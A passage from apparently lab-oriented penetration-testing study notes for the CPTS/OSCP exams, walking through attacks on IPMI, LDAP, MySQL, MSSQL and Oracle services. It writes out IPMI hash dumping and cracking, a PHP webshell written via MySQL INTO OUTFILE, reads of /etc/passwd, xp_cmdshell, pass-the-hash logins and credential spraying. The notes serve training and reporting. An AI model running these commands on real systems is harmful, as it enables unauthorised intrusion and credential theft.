ipmitool -I lanplus -H <target> -U ADMIN -P ADMIN chassis status  # power state etc.
```

> **Cipher 0 (if `ipmi-cipher-zero` said VULNERABLE):** the BMC accepts logins with **no password check** for a valid username. Test with any password: `ipmitool -I lanplus -C 0 -H <target> -U Administrator -P anything user list`. Report it as critical; don't change anything on a BMC.

#### Step 3 — Dump password hashes (IPMI 2.0 "RAKP" flaw)

If the defaults fail: IPMI 2.0's login handshake (called **RAKP**) has a design flaw. When a client starts logging in with a **valid username**, the BMC sends back a **salted hash of that user's password** _before_ the client has proved anything. So anyone who can reach 623/udp can collect hashes for valid users and crack them offline. It's part of the IPMI 2.0 standard itself, so there's no patch.

```bash
# ── ATTACKER MACHINE (msfconsole) ─────────────────────────────
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS <target>
set OUTPUT_HASHCAT_FILE ipmi.txt      # save hashes in hashcat format
run
#   [+] IPMI - Hash found: ADMIN:8e160d48...:a3e82878...
#   [+] IPMI - Hash for user 'ADMIN' matches password 'ADMIN'   ← cracked a common one already
```

The module tries common usernames (`USER_FILE`) and also cracks easy passwords on the spot (`CRACK_COMMON`). Unknown username? Add names you've collected elsewhere to a file and `set USER_FILE <file>`.

> ⚠️ **OSCP:** this is a Metasploit auxiliary module — it uses your **one** Metasploit machine. If that's a problem, look for a standalone RAKP hash-dump script (search "IPMI RAKP hash dump"), and read it before running it. **CPTS:** no restriction.

#### Step 4 — Crack the hash

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
hashcat -m 7300 ipmi.txt /usr/share/wordlists/rockyou.txt            # dictionary
hashcat -m 7300 ipmi.txt -a 3 '?1?1?1?1?1?1?1?1' -1 ?d?u              # HP iLO factory default: 8 × (digit or UPPERCASE)
#   -a 3 = mask attack · -1 ?d?u defines charset 1 as digits + uppercase · ?1 ×8 = 8 characters from it
```

Hash mode → [[hashcat]]. A hash line that starts with `user:` needs `--username` so hashcat ignores the name.

#### Step 5 — Use it

- **Log in to the BMC** (web console / SSH) → you control the server's hardware: console, power, virtual media. Screenshot it for the report; **don't** power-cycle or reinstall anything on a test.
- **Password reuse is the big win.** BMC passwords are often reused for **root over SSH**, other BMCs and admin consoles. HTB's real-world example: one cracked IPMI hash → root SSH on many critical servers. Spray it → [[netexec]] / [[credentials]].

> **Report it:** default BMC credentials, cipher 0, and the RAKP hash exposure. Remediation: there's no fix for RAKP itself — use **long, unique** BMC passwords and put BMCs on a **separate management network** that ordinary hosts can't reach.

---

## LDAP (389 / 636)

Active Directory domain controllers expose it; anonymous bind sometimes dumps the directory.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nmap -p 389 --script ldap-rootdse <target>                     # domain name + DC hostname (defaultNamingContext, dnsHostName)
ldapsearch -x -H ldap://<target> -s base namingcontexts       # find the base DN
ldapsearch -x -H ldap://<target> -b "DC=domain,DC=local"      # dump (if anonymous allowed)
```

Look for: users, groups, and **description** fields (passwords are sometimes left there). Full AD workflow → [[0.3 enumeration]].

---

## Databases

Try blank and default credentials first (`creds search mssql` / `mysql` / `postgres` → [[hydra#Default Credentials & Credential Stuffing|default creds]]). A database often holds the next credential — or gives command execution.

### MySQL (3306)

MySQL is an open-source relational database, usually on **TCP 3306**. It's the "M" in the **LAMP** (Linux/Apache/MySQL/PHP) and **LEMP** (Nginx) stacks, so a web app on the same box almost always has a MySQL account and connection string sitting in a config file on disk. **MariaDB** is a drop-in fork — same client, same commands; the banner just says MariaDB. It shouldn't face the internet, but temporary/forgotten exposure is common.

What's worth pulling: application tables (customers, usernames, **password hashes**, emails, config), the `mysql.user` table (DB-account hashes), and — with enough privilege — local file read/write and even command execution.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 3306 --script "mysql*" <target>
```

Useful scripts (several run in `-sC` already):

|Script|What it does|
|---|---|
|`mysql-info`|Protocol, **exact version**, capabilities, auth-plugin, salt|
|`mysql-empty-password`|Checks root (and others) for a blank password|
|`mysql-enum`|Enumerates valid usernames|
|`mysql-users` / `mysql-databases`|Lists accounts / databases (needs creds)|
|`mysql-dump-hashes`|Dumps password hashes (needs creds)|
|`mysql-vuln-cve2012-2122`|Auth-bypass check (old MySQL/MariaDB)|

> **[FIELD NOTE] `mysql-empty-password` is a classic false positive.** HTB's scan reported `root account has empty password` and listed ten "valid" accounts — but the box actually used a fixed root password. **Always confirm by connecting.** An empty-password report means "try it", not "it's true".

#### Step 2 — Connect

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
mysql -u root -h <target>                 # blank password?
mysql -u root -pP4SSw0rd -h <target>      # NO space between -p and the password
mysql -u root -p -h <target>              # prompt for the password instead (keeps it out of history)
```

> **`-p` quirk:** the password is glued to the flag — `-pP4SSw0rd`, not `-p P4SSw0rd` (a space makes mysql read the next word as the database name). A bare `-p` prompts interactively.

Reading the errors:

|Message|Meaning|
|---|---|
|`ERROR 1045 (28000): Access denied … (using password: NO)`|Blank password rejected — you need a real one|
|`ERROR 1045 … (using password: YES)`|Wrong password|
|`ERROR 2002 / 2003 … Can't connect`|Not reachable / bound to localhost only (`bind-address` / `skip-networking`)|
|`Host '…' is not allowed to connect`|Your IP isn't in the account's allowed hosts|

#### Step 3 — Enumerate from the prompt

```sql
show databases;                                   -- what's here
select version();                                 -- exact version → searchsploit
select user(); select current_user();             -- who am I / from where
use <database>;  show tables;                      -- pick a DB, list its tables
show columns from <table>;                         -- column names
select * from <table>;                             -- dump it
select * from <table> where <col> = "<string>";    -- search

-- credentials to loot
select user,authentication_string from mysql.user; -- DB-account hashes (8.0/5.7; older: `password` col)
select host,unique_users from sys.host_summary;     -- which hosts/users connect
```

The databases that always exist: **`information_schema`** and **`sys`** (metadata / management), **`performance_schema`**, and **`mysql`** (accounts + grants — `mysql.user` is the hash target). The real prize is usually a **custom app database** (e.g. `wordpress`) holding user tables and config.

|Command|Description|
|---|---|
|`mysql -u <user> -p<pass> -h <IP>`|Connect (no space after `-p`)|
|`show databases;`|List databases|
|`use <database>;`|Select a database|
|`show tables;`|List tables in the selected database|
|`show columns from <table>;`|List a table's columns|
|`select * from <table>;`|Dump a table|
|`select * from <table> where <col> = "<str>";`|Search a table|

#### Step 4 — Privileged abuse (file read/write → RCE)

With a high-privilege account you can go past reading data:

```sql
-- what can this account do, and is file I/O allowed?
show grants;
show variables like 'secure_file_priv';    -- '' = read/write anywhere · NULL = disabled · /path = limited

-- read local files as the mysql OS user
select load_file('/etc/passwd');
select load_file('/var/www/html/config.php');    -- app DB creds, reused elsewhere

-- write a webshell IF secure_file_priv allows it AND you know the webroot
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/sh.php';
```

> **`secure_file_priv` is the gate.** Empty = `LOAD_FILE` / `INTO OUTFILE` work anywhere (read `/etc/passwd`, drop a webshell). A path = limited to that directory. `NULL` = disabled. (MSSQL's `xp_cmdshell`, below, is the direct-RCE equivalent.)

#### `mysqld.cnf` — dangerous settings (on a compromised host)

Config lives in `/etc/mysql/` (`mysqld.cnf` plus files under `conf.d/`). `grep -v "#" /etc/mysql/mysql.conf.d/mysqld.cnf | sed -r '/^\s*$/d'`.

|Setting|Why it matters to you|
|---|---|
|`user`|OS account MySQL runs as — if it's `root`, your file writes land as root|
|`password`|A password **in cleartext** in the config — read it via LFI or a shell and reuse it|
|`admin_address`|Admin-interface listen IP — also set in cleartext|
|`bind-address = 0.0.0.0`|Listening on all interfaces (vs `127.0.0.1` = localhost only)|
|`secure_file_priv`|Blank/unset → `LOAD_FILE` / `INTO OUTFILE` enabled (file read/write)|
|`debug` / `sql_warnings`|Verbose error output → leaks query structure and data (aids SQLi)|

> **Report it:** a cleartext password in a world-readable `mysqld.cnf`, `secure_file_priv` empty, or MySQL exposed to the network are all findings. Credentials found here get tried on **SSH and every other service** — reuse is the norm.

### MSSQL (1433)

Microsoft SQL Server is Microsoft's database, usually on Windows hosts (often domain-joined). It's high value: valid credentials can mean reading every database, and with admin rights, **running commands on the Windows host**.

|Port|Use|
|---|---|
|**1433/tcp**|The database (default instance)|
|1434/udp|SQL Browser — lists instances and their ports|
|1434/tcp|DAC — emergency admin connection, normally local-only|

**Two kinds of login — the beginner trap:**

|Login type|What it is|mssqlclient flag|
|---|---|---|
|**SQL authentication**|Accounts that exist only inside SQL Server, e.g. **`sa`** (the built-in admin)|_(none)_|
|**Windows authentication**|A **local Windows** or **domain** account (checked against the SAM or the domain controller)|**`-windows-auth`**|

If a password "doesn't work", try it as the other login type. Also try 'Run as Administrator' and every password you've found.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 1433 --script ms-sql-info,ms-sql-ntlm-info,ms-sql-empty-password <target>

# HTB's fuller version — also tries sa with a blank password for the scripts that need a login
sudo nmap -sV -p 1433 --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes \
  --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER <target>

nxc mssql <target>                    # one line: hostname, domain, version
```

`--script-args` gives the scripts a login to use (`mssql.username=sa`, empty `mssql.password=`). The scripts that need one (`xp-cmdshell`, `tables`, `dump-hashes`…) only return data if that login works.

Reading HTB's output:

```
1433/tcp open  ms-sql-s Microsoft SQL Server 2019 15.00.2000.00; RTM   ← version; RTM = no service pack
| ms-sql-ntlm-info:
|   NetBIOS_Computer_Name: SQL-01                                     ← hostname
|   DNS_Domain_Name: SQL-01                                           ← domain (same as host = NOT domain-joined)
|   Product_Version: 10.0.17763                                        ← Windows build (Server 2019)
| ms-sql-info:
|     Instance name: MSSQLSERVER                                       ← default instance
|     Post-SP patches applied: false                                   ← unpatched → searchsploit
|     Named pipe: \\10.129.201.248\pipe\sql\query                      ← also reachable over SMB named pipes
```

> **Metasploit's `auxiliary/scanner/mssql/mssql_ping`** gives the same info. ⚠️ **OSCP:** auxiliary modules count toward your one Metasploit machine — use the Nmap scripts or `nxc mssql` instead.

#### Step 2 — Get a login

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc mssql <target> -u sa -p '' --local-auth                 # blank sa password (SQL login)
nxc mssql <target> -u sa -p 'sa' --local-auth               # other common defaults: sa, password, Password123
nxc mssql <target> -u <user> -p '<pass>'                    # Windows/domain account
nxc mssql <subnet>/24 -u <user> -p '<pass>'                 # where else does a found credential work?
```

For nxc, `--local-auth` = **SQL login**; without it = **Windows login**. `(Pwn3d!)` = you're **sysadmin** (full control). More on nxc → [[netexec]].

Where else credentials turn up: web app config files (`web.config` connection strings), scripts, and **SSMS** (SQL Server Management Studio, the admin GUI) — it can save logins on admin workstations → [[windows]] (credential hunting).

#### Step 3 — Connect

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
mssqlclient.py sa:'<pass>'@<target>                                  # SQL login
mssqlclient.py <user>:'<pass>'@<target> -windows-auth                # local Windows account
mssqlclient.py <DOMAIN>/<user>:'<pass>'@<target> -windows-auth       # domain account
mssqlclient.py <DOMAIN>/<user>@<target> -windows-auth -hashes :<NT>  # pass-the-hash
#   Kali names it impacket-mssqlclient — same tool, same arguments
```

`SQL>` = you're in. Type `help` for mssqlclient's built-in commands.

#### Step 4 — Look around

**Who am I, and how powerful?**

```sql
SELECT @@version;                          -- SQL Server + Windows version
SELECT SYSTEM_USER;                        -- the login you're using
SELECT IS_SRVROLEMEMBER('sysadmin');       -- 1 = sysadmin (full control) · 0 = not
```

**mssqlclient shortcuts** (type at the `SQL>` prompt):

|Command|Shows|
|---|---|
|`enum_db`|Databases|
|`enum_logins`|Server logins and their roles|
|`enum_users`|Users in the current database|
|`enum_impersonate`|Logins you're allowed to **impersonate** (act as) — a privesc lead|
|`enum_links`|**Linked servers** — other SQL servers this one can query|

**Browse the data:**

```sql
SELECT name FROM sys.databases;                                 -- all databases
USE <db>;                                                       -- switch database
SELECT table_name FROM <db>.INFORMATION_SCHEMA.TABLES;          -- its tables
SELECT * FROM <db>.dbo.<table>;                                 -- read one (dbo = default schema)
```

**Default databases — skip these, look at the others:**

|Database|Purpose|
|---|---|
|`master`|System info for the whole instance|
|`model`|Template copied for every new database|
|`msdb`|SQL Server Agent jobs & alerts|
|`tempdb`|Temporary objects|
|`resource`|Read-only system objects (hidden)|

Any database **not** in this list was created by someone — that's where users, passwords and business data live.

#### Step 5 — What it leads to

|Finding|Leads to|
|---|---|
|`IS_SRVROLEMEMBER('sysadmin') = 1`|Run Windows commands with `xp_cmdshell` (`enable_xp_cmdshell` → `xp_cmdshell whoami`)|
|`enum_impersonate` lists a login|Act as that login (possibly sysadmin)|
|`enum_links` lists a server|Run queries — sometimes as admin — on another SQL server|
|Password hashes / creds in a table|Crack / reuse → [[credentials]]|

> **Shell from `xp_cmdshell`?** It runs as the SQL service account (often `NT SERVICE\MSSQLSERVER`). Service accounts normally hold **`SeImpersonatePrivilege`** → Potato attack → SYSTEM → [[windows]].

The full attack techniques (impersonation, linked servers, hash capture) belong to the HTB _Attacking Common Services_ module — they'll get their own note when you reach it.

#### Dangerous settings — what to note for the report

|Setting|Why it matters|
|---|---|
|Weak / default / blank **`sa`** password|Full sysadmin access|
|Clients connect **without encryption**|Logins and data readable on the network|
|**Self-signed** certificate|Easier to impersonate the server (man-in-the-middle)|
|**Named pipes** enabled|Another way in, over SMB|
|Unpatched version (`RTM`, `Post-SP patches applied: false`)|Known CVEs → `searchsploit "sql server 2019"`|

### Oracle TNS (1521)

Oracle Database is a big commercial database, common in finance, healthcare and retail. **TNS** (Transparent Network Substrate) is its network protocol, and the **TNS listener** on **TCP 1521** is the front door: it receives connections and passes them to the right database.

**Two words you need before anything works:**

|Term|Meaning|Example|
|---|---|---|
|**SID** (System Identifier)|Name of one **database instance**. You must give it when connecting — a wrong SID = no connection|`XE`, `ORCL`|
|**Service name**|Newer way to name a database (Oracle 12c+, pluggable databases). Works like a SID in the connection string|`orcl`, `PDB1`|

So the order is always: **find the SID → find credentials → connect**.

#### Step 0 — Tools (install before the exam)

You need two tools: **ODAT** (finds SIDs, guesses passwords, uploads files) and **sqlplus** (Oracle's own client, to log in and run queries). There are two ways to get ODAT. Pick **one**.

**Option A — Kali package (easiest):**

```bash
# ── ATTACKER MACHINE (Kali) ───────────────────────────────────
sudo apt install odat oracle-instantclient-sqlplus
odat --help                 # run it as:  odat <module> …
sqlplus -v
```

**Option B — from GitHub (Pwnbox/Parrot, or if the Kali package is missing/broken):** this is HTB's `git clone` method. ODAT needs Oracle's Python driver (`cx_Oracle`) and a few Python libraries, so it takes more steps:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt-get update && sudo apt-get install -y build-essential python3-dev libaio1 libgmp-dev python3-scapy

# 1. Oracle's Python driver (cx_Oracle)
cd ~ && wget https://files.pythonhosted.org/packages/source/c/cx_Oracle/cx_Oracle-8.3.0.tar.gz
tar xzf cx_Oracle-8.3.0.tar.gz && cd cx_Oracle-8.3.0
python3 setup.py build && sudo python3 setup.py install

# 2. ODAT itself
cd ~ && git clone https://github.com/quentinhardy/odat.git && cd odat/
git submodule init && git submodule update
pip3 install colorlog termcolor passlib python-libnmap pycryptodome openpyxl
./odat.py -h                # run it as:  ./odat.py <module> …   (from inside the odat folder)
```

> On Kali, `pip3 install` may refuse with "externally-managed-environment" → add `--break-system-packages`, or use a venv. Check the ODAT README if a step fails — dependencies change between versions.

**sqlplus on Pwnbox/Parrot** (Option A already installs it on Kali):

```bash
sudo apt update && sudo apt upgrade parrot-core && sudo apt install oracle-instantclient-sqlplus
```

**Which command name?** Option A → `odat …`. Option B → `./odat.py …` from inside `~/odat`. **The arguments are identical**; this note writes `odat`.

> **`sqlplus: error while loading shared libraries: libsqlplus.so`?** Tell the system where Oracle's libraries are, then retry:
> 
> ```bash
> ls /usr/lib/oracle/                    # find the real version folder first (e.g. 12.2, 19.6)
> sudo sh -c "echo /usr/lib/oracle/12.2/client64/lib > /etc/ld.so.conf.d/oracle-instantclient.conf"; sudo ldconfig
> ```

**OSCP vs CPTS — getting tools ready:**

||OSCP|CPTS|
|---|---|---|
|Attack machine|Your own Kali VM|HTB **Pwnbox** (in the browser) or your own VM over the VPN|
|Install tools|**Before the exam** — Option A on Kali|On **Pwnbox** use Option B (a fresh Pwnbox may need it again); on your own VM, install beforehand|
|Using ODAT|Run specific modules only — avoid `odat all` (see the ⚠️ box in Step 3)|No restriction|

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 1521 <target> --open
#   1521/tcp open  oracle-tns  Oracle TNS listener 11.2.0.2.0 (unauthorized)
```

`11.2.0.2.0` = **Oracle 11g** (→ `searchsploit oracle 11.2`). **`(unauthorized)`** only means the listener refused Nmap's status query — it doesn't mean you can't connect.

#### Step 2 — Find the SID

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -p 1521 -sV --script oracle-sid-brute <target>     # guesses common SIDs (slow, ~1 min)
#   | oracle-sid-brute:
#   |_  XE                                                    ← the SID

odat sidguesser -s <target>                                    # same with ODAT
```

Common SIDs worth trying by hand: `XE` (Express Edition), `ORCL`, `ORACLE`, `PROD`, `DEV`.

#### Step 3 — Find credentials

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
odat passwordguesser -s <target> -d XE        # tries Oracle's built-in default accounts against SID XE
#   [+] Valid credentials found: scott/tiger
```

Default accounts that are still found surprisingly often:

|User / password|Notes|
|---|---|
|`scott` / `tiger`|Old demo account|
|`sys` / `change_on_install`|Oracle 9 default (Oracle 10+ has no default)|
|`system` / `manager` · `system` / `oracle`|Common admin defaults|
|`dbsnmp` / `dbsnmp`|Monitoring account|

> **ODAT skips locked accounts** (`'mdsys' account is locked, so skipping…`) — that's normal and saves you lockouts.

> ⚠️ **OSCP:** `odat all` runs **every** module, including ones that exploit for you. Run the specific modules you need (`sidguesser`, `passwordguesser`, `utlfile`…) so you know exactly what each step does, and check the current exam guide on automated exploitation. **CPTS:** no restriction.

#### Step 4 — Connect with sqlplus

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sqlplus scott/tiger@<target>/XE                # user/password@host/SID
sqlplus scott/tiger@<target>:1521/XE           # with the port, if it's not 1521 by default
sqlplus scott/tiger@<target>/XE as sysdba      # try to log in as database ADMIN (SYSDBA)
```

|Message|Meaning|
|---|---|
|`Connected to: Oracle Database 11g …`|You're in (`SQL>` prompt)|
|`ORA-28002: the password will expire within 7 days`|**Just a warning** — you're still connected|
|`ORA-01017: invalid username/password`|Wrong credentials|
|`ORA-12505` / `ORA-12514`|Wrong **SID** / service name — go back to Step 2|
|`ORA-28000: the account is locked`|Locked — try another account|

> **Always try `as sysdba`.** SYSDBA is the database's top admin role. HTB's `scott` couldn't do anything as a normal user but got full admin with `as sysdba` — a misconfiguration worth trying with every account you find.

#### Step 5 — Look around

```sql
SELECT * FROM v$version;                          -- exact Oracle version
SELECT user FROM dual;                            -- who am I
SELECT * FROM user_role_privs;                    -- my roles (DBA = admin)
SELECT * FROM session_privs;                      -- my privileges
SELECT username FROM all_users;                   -- every database account
SELECT owner, table_name FROM all_tables
  WHERE owner NOT IN ('SYS','SYSTEM','XDB','MDSYS','CTXSYS','OUTLN');   -- skip Oracle's own tables
SELECT * FROM <owner>.<table>;                    -- read one
```

> `dual` is a built-in one-row dummy table — Oracle needs a `FROM` in every `SELECT`, so `dual` fills that slot.

Read `user_role_privs`: **`DBA`** in `GRANTED_ROLE` = full database admin. Just `CONNECT` / `RESOURCE` = a normal user.

#### Step 6 — With admin (SYSDBA / DBA): what it leads to

**Password hashes → crack offline**

```sql
SELECT name, password, spare4 FROM sys.user$ WHERE password IS NOT NULL OR spare4 IS NOT NULL;
--   SYS     FBA343E7D6C8BC9D
--   SYSTEM  B5073FE1DE351687
```

|Column|Hash type|hashcat|
|---|---|---|
|`password` (16 hex chars)|Old Oracle DES-based hash (10g and older, still stored on 11g)|`-m 3100`, format `HASH:USERNAME`|
|`spare4` (`S:…`)|Oracle 11g SHA-1|`-m 112`|

Cracking → [[credentials]] / [[hashcat]]. Cracked DB passwords are often reused for OS accounts.

**File upload → web shell.** If the database server also runs a web server, an admin account can write files into its web root (Oracle's `UTL_FILE` package; ODAT's `utlfile` module wraps it):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
echo "Oracle File Upload Test" > testing.txt                     # harmless test file first
odat utlfile -s <target> -d XE -U scott -P tiger --sysdba \
  --putFile 'C:\inetpub\wwwroot' testing.txt ./testing.txt        # Windows/IIS web root
#   Linux/Apache: --putFile /var/www/html testing.txt ./testing.txt
curl http://<target>/testing.txt                                  # "Oracle File Upload Test" = it works
```

|OS|Default web root|
|---|---|
|Linux|`/var/www/html`|
|Windows (IIS)|`C:\inetpub\wwwroot`|

Test with a **harmless file first** — antivirus/IDS react to web-shell content, and you want to know the upload path works before you trip them. Then upload a web shell in the web server's language (IIS → `.aspx`) → [[shells]].

#### Config files — what to read on a compromised host

Both live in `$ORACLE_HOME/network/admin/` (e.g. `C:\oracle\product\19.0.0\dbhome_1\network\admin\`).

|File|Side|What's in it for you|
|---|---|---|
|`tnsnames.ora`|**Client**|Service names → host + port for every database the client knows: **new database hosts and SIDs/service names**|
|`listener.ora`|**Server**|Which SIDs the listener serves (`SID_NAME`), its hostname, its port|

```
ORCL =
  (DESCRIPTION =
    (ADDRESS = (PROTOCOL = TCP)(HOST = 10.129.11.102)(PORT = 1521))   ← database host + port
    (CONNECT_DATA = (SERVICE_NAME = orcl))                             ← what to put after the /
  )
```

`tnsnames.ora` entries can also contain `USER` / `PASSWORD` fields — always `grep -i pass` them.

> **Report it:** default accounts (`scott/tiger`, `dbsnmp/dbsnmp`), normal users allowed `as sysdba`, and a database account able to write into the web root are all findings.

### Redis (6379) / MongoDB (27017)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
redis-cli -h <target>                     # info · keys * · get <key> · config get dir
mongosh mongodb://<target>:27017          # show dbs · use <db> · show collections · db.<col>.find()
#   (older Kali: `mongo` — deprecated, replaced by mongosh)
```

---

## Internal Services — Ports You Can Only See From Inside

Once you have a shell, list what's listening **locally**. Services bound to `127.0.0.1` never showed up in your Nmap scan, and admins often protect them weakly because "only localhost can reach it." (SNMP bound to `127.0.0.1` via `agentaddress` is a common one — reachable now that you're inside.)

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
ss -tulpn                  # or: netstat -tulpn   (Windows: netstat -ano | findstr LISTENING)
```

```
tcp  0.0.0.0:80       LISTEN   ← reachable from anywhere (already in your scan)
tcp  127.0.0.1:8888   LISTEN   ← localhost ONLY — investigate
```

`-t` TCP · `-u` UDP · `-l` listening · `-p` owning process (blank/`-` = you need root to see it) · `-n` numbers, no name lookups.

```bash
# ── TARGET MACHINE — what is it? ──────────────────────────────
nc 127.0.0.1 8888
curl -s http://127.0.0.1:8888/

# ── ATTACKER MACHINE — reach it from your box with an SSH tunnel ──
ssh -L 8888:127.0.0.1:8888 user@<target>     # then browse http://127.0.0.1:8888
```

No SSH? Chisel / Ligolo-ng → [[pivoting]]. (Meterpreter `portfwd` also works — ⚠️ OSCP Metasploit limit.)

---

## Quick Reference — Port → First Step

|Port|Service|First step|
|---|---|---|
|21|FTP|`nmap -sV -sC -p21` → `ftp` as anonymous → `wget -m` → test `put`|
|22|SSH|banner → OS/version · `ssh-auth-methods` (publickey only?) · `nxc ssh` / found keys · `ssh-audit` for the report|
|25/465/587|SMTP|`nmap -sC` → `nc` + `EHLO` → `smtp-user-enum` (VRFY/RCPT, test a fake name first) → `smtp-open-relay`|
|53|DNS|`dig ns/any … @<target>` → `dig axfr <domain> @<target>` (every zone) → `dnsenum` brute force|
|69/udp|TFTP|`nmap -sU -p69 --script tftp-enum` → `tftp` → `get <guessed file>`|
|80/443/8080/8443|HTTP(S)|`curl -I`, `whatweb`, `gobuster dir`|
|110/995|POP3(S)|`nmap -sC` (cert → hostname/email) → `openssl s_client -connect <target>:995 -quiet` → `USER`/`PASS`/`RETR 1` · inbox only|
|111/2049|rpcbind / NFS|`nmap --script "nfs*"` → `showmount -e` → `mount` → `ls -n` → impersonate UID|
|135/139/445|SMB / RPC|`nxc smb` → `smbclient -N -L` → `rpcclient -U "" -N` → `enum4linux-ng -A`|
|135 (+445)|WMI|`nxc wmi` → `wmiexec.py user:pass@<target>` (admin creds; output via SMB)|
|143/993|IMAP(S)|`nmap -sC` → `openssl s_client -connect <target>:993 -quiet` → `a1 LOGIN u p` → `LIST` → `EXAMINE <folder>` → `FETCH 1 BODY.PEEK[]` · check **every** folder · `hydra -e nsr`|
|161/udp|SNMP|`onesixtyone` (find community) → `snmpwalk -v2c -c <str>` (esp. process-args `…25.4.2.1.5`) → `braa` · 161 open, no string works = likely v3|
|389/636|LDAP|`ldapsearch -x … namingcontexts`|
|512/513/514|R-services|`nmap -sV -p512-514` → `rlogin <target> -l <user>` / `rsh … id` (trust files: `+ +`) → `rwho`, `rusers`|
|623/udp|IPMI (BMC: iLO/iDRAC/Supermicro)|`nmap -sU -p623 --script ipmi-version` → default creds (`ADMIN:ADMIN`, `root:calvin`) → RAKP hash dump → `hashcat -m 7300` → reuse on SSH|
|873|Rsync|`rsync rsync://<target>/` (+ guess hidden modules) → `rsync -av --list-only rsync://<target>/<mod>` → download · writable? test file → SSH key / web shell|
|1433|MSSQL|`nmap --script ms-sql-*` → `nxc mssql` (blank `sa`? try `-windows-auth`) → `mssqlclient.py` → `IS_SRVROLEMEMBER('sysadmin')`|
|1521|Oracle TNS|`nmap --script oracle-sid-brute` (SID) → `odat passwordguesser -d <SID>` → `sqlplus u/p@<target>/<SID> as sysdba` → `sys.user$` hashes|
|3306|MySQL|`nmap --script "mysql*"` (confirm empty-pw by hand) → `mysql -u root -p<pass> -h <target>` → `mysql.user` hashes · `secure_file_priv` → file R/W|
|3389|RDP|`nmap --script "rdp*"` (hostname, OS, NLA) → `nxc rdp` → `xfreerdp /cert:ignore`|
|5985/5986|WinRM|`Microsoft-HTTPAPI/2.0` = WinRM → `nxc winrm` (Pwn3d!) → `evil-winrm` (`-H` hash, `-S` for 5986)|
|6379|Redis|`redis-cli -h <target>` → `keys *`|
|27017|MongoDB|`mongosh mongodb://<target>:27017`|

---

## Exam Tips (CPTS / OSCP)

- **`-p-` on every host, every time** — and save with `-oA`. Missing one port loses you the box, and the files are report evidence.
- **Scan with `sudo`** — otherwise you silently get the slower connect scan.
- **Host "down" but you know it's there?** `-Pn`. Many Windows hosts drop ping.
- **`filtered` isn't empty** — a fast ICMP reject means a firewall rule targets that port; come back to it, especially after pivoting.
- **UDP top-100 when stuck** — SNMP on 161 and IPMI on 623 are the classic missed footholds; always walk the process-arguments OID (`1.3.6.1.2.1.25.4.2.1.5`) for leaked passwords.
- **Null/guest sessions first** on SMB and RPC; anonymous first on FTP and LDAP; `public`/`private` first on SNMP.
- **Build a username list before any brute force** — SMTP `VRFY`, `rpcclient enumdomusers`, `--rid-brute`, SNMP `sysContact` — and check the lockout policy first.
- **`searchsploit` every version `-sV` gives you** — then read the exploit before running it.
- **Every credential gets tried on every service** — SSH, SMB, WinRM, RDP, databases.
- **Scanning through a pivot?** Use `-sT -Pn` — SYN and ping scans don't work through a SOCKS proxy.
- **OSCP:** Metasploit (auxiliary scanners included) is one machine only; no mass scanners like Nessus/OpenVAS; no sqlmap — check the current exam guide.